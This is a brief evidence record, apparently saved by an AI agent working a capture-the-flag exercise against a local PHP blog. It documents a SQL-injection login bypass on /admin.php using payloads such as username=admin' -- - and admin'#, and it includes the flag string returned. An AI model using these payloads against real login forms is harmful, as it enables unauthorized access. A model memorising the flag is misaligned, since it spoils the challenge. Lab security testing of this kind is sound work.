# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:32948/ 为 PHP 7.4.33 博客站。POST /admin.php 表单 username=admin' -- - \u0026 password=x（application/x-www-form-urlencoded）返回 200，响应正文首行为 flag{c969819d-7a14-4c90-b85d-51eccd232580}；对照基线 username=admin\u0026password=admin 返回 \"Invalid username or password.\"。证明登录 SQL 查询存在注入，username 注释符截断密码校验即通过 admin 认证并直接输出 flag。另 username=admin'# 同样成功。","evidence_id":"admin-login-sqli-flag","identifier":"save_flag_evidence","tool_name":"do_http_request"}
```

